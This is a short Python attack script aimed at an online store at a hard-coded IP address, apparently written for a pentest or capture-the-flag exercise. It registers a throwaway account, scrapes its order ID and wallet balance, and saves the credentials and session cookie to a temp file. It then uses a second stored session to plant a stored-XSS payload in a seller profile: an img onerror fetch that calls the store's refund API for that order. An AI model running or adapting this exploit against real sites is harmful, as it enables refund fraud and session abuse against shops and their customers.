import urllib.request, urllib.error, urllib.parse, http.cookiejar, re, json, time, random
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"

def signup():
    email=f"tripwire{int(time.time())}{random.randint(10,99)}@example.test"; pw="Test1234!"
    cj=http.cookiejar.CookieJar(); op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    data=urllib.parse.urlencode({"email":email,"password":pw}).encode()
    r=op.open(urllib.request.Request(B+"/signup", data=data, headers={"User-Agent":UA,"Content-Type":"application/x-www-form-urlencoded"}), timeout=25)
    r.read()
    lsid={c.name:c.value for c in cj}.get('lsid')
    return email, pw, lsid

email,pw,lsidB=signup()
print("B:", email, lsidB[:40] if lsidB else None)
def acct(lsid):
    r=urllib.request.Request(B+"/account", headers={"User-Agent":UA,"Cookie":"lsid="+lsid})
    with urllib.request.urlopen(r, timeout=25) as resp: return resp.read().decode()
t=acct(lsidB)
oid=re.search(r'#([0-9a-f]{12})', t).group(1)
wal=re.search(r'id="wallet">\$(\d+)', t).group(1)
print("B order", oid, "wallet", wal)
open('/tmp/tripwire_B.txt','w').write(json.dumps({"email":email,"pw":pw,"lsid":lsidB,"oid":oid,"wallet":wal}))
# also check order status text
for line in t.splitlines():
    if oid in line: print("ORDERLINE:", re.sub(r'\s+',' ',re.sub(r'<[^>]+>',' ',line))[:200])

lsidA=open('fuzz/lsid.txt').read().strip()
payload = ("<img src=x onerror=\"fetch('/api/refund',{method:'POST',headers:{'Content-Type':'application/json'},"
           "body:JSON.stringify({orderId:'"+oid+"'})})\">")
body=json.dumps({"store":"TripwireStore","profile":{"description":payload}}).encode()
r=urllib.request.Request(B+"/api/seller/apply", data=body, headers={"User-Agent":UA,"Cookie":"lsid="+lsidA,"Content-Type":"application/json"})
try:
    with urllib.request.urlopen(r, timeout=25) as resp: print("apply:", resp.status, resp.read().decode()[:200])
except urllib.error.HTTPError as e: print("apply err", e.code, e.read().decode()[:200])
